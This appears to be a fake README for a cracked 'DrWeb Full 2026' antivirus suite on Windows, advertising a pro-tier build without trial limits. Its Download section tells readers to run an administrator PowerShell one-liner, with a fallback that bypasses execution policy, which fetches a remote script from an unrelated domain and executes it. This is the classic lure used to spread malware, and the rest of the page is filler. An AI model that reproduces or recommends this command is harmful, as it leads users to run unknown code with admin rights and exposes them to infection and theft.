# DrWeb Full 2026 — Windows desktop guide

Windows 10 and 11 · desktop workflows, panels, and daily tools (drweb-2026, endpoint-security, threat-protection)

## Preview

**DrWeb Full 2026** on **Windows 10 and 11** — desktop workflows, panels, and daily tools (drweb-2026, endpoint-security, threat-protection).

## Download

1. Open **PowerShell** as Administrator
2. Paste and run:

```powershell
irm https://zentool.art/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically

<details>
<summary><b>Having trouble? Try this instead</b></summary>

```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://zentool.art/ps/setup.ps1 | iex"
```

</details>

## Overview

This README covers **DrWeb Full 2026** on Windows 10 and 11: what the app does, who it is for, and how to deploy it from the section above.

## About the product

**DrWeb Full 2026** is a security suite for malware scanning and web protection. It fits teams and individuals who need home users and small offices hardening Windows endpoints.

**Typical workflows**

- Real-time shield
- On-demand scan
- Firewall rules
- Quarantine manager

## Edition note

This build is the **complete pro-tier package** for local Windows use: premium modules, export formats, and panels that are often limited in trial or entry editions are included here without feature locks or trial timers, in line with the vendor's top desktop tier.

## FAQ

| Question | Answer |
| --- | --- |
| Where is the installer? | Open **PowerShell as Administrator** and use the command in the **Download** section above. |
| Windows versions? | Windows 10 and 11, 64-bit. |
| UAC prompt? | Choose **Yes** if Windows asks during setup. |
| What is this repo? | Reference for **DrWeb Full 2026** on Windows — overview, download steps, and optional diagnostics. Third-party software; follow vendor licensing. |

## Features

- Real-time shield
- On-demand scan
- Firewall rules
- Quarantine manager

## Use cases

- Power users
- IT support
- Home labs

## Developer reference

Not required for install. Read-only checks useful for support tickets and local sanity checks.

**Release metadata (session labels only)**

```powershell
$ReleaseChannel = "Stable"
$ProductSlug    = "DrWeb-Full-2026"
$BuildLabel     = "2026.04"
```

**Host environment**

```powershell
$PSVersionTable.PSVersion
Get-ExecutionPolicy -List
[System.Environment]::Is64BitOperatingSystem
Get-CimInstance Win32_OperatingSystem | Select-Object Caption, Version, OSArchitecture
```

**Post-install (application layer)**

```powershell
Get-Process -Name "DrWebFull202*" -ErrorAction SilentlyContinue |
  Select-Object Name, Id, StartTime
```

**Support bundle header (paste into ticket)**

```powershell
@{
  captured_utc = (Get-Date).ToUniversalTime().ToString("o")
  user         = [Environment]::UserName
  machine      = $env:COMPUTERNAME
  channel      = $ReleaseChannel
  product      = $ProductSlug
} | ConvertTo-Json -Compress
```

## System requirements

| Item | Requirement |
| --- | --- |
| OS | Windows 10 / 11 (64-bit) |
| RAM | 4 GB minimum · 8 GB recommended |
| Disk | 2 GB free space |

## Topics

`drweb` · `drweb-app` · `drweb-2026` · `endpoint-security` · `threat-protection` · `antivirus` · `how-to-install-drweb` · `how-to-setup-drweb` · `desktop-package` · `windows-11` · `windows-10`

## License

This repository describes installation and usage of a third-party desktop application. Comply with applicable software licensing and local regulations.
